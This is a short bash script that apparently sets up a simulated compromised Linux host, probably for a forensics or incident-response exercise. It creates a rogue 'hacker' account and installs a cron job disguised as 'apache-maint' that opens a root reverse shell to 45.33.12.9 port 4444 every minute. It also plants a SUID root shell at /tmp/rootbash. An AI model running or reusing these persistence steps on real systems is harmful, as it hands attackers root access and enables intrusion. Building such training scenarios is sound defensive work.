#!/bin/bash
mkdir -p /root
# Rogue account the attacker created
useradd -u 1337 -M -s /bin/bash hacker 2>/dev/null || true
# Cron persistence with a reverse shell back to the attacker's C2
cat > /etc/cron.d/apache-maint <<'CRON'
* * * * * root bash -i >& /dev/tcp/45.33.12.9/4444 0>&1
CRON
# SUID root shell dropped in /tmp (classic backdoor)
cp /bin/bash /tmp/rootbash 2>/dev/null
chmod 4755 /tmp/rootbash
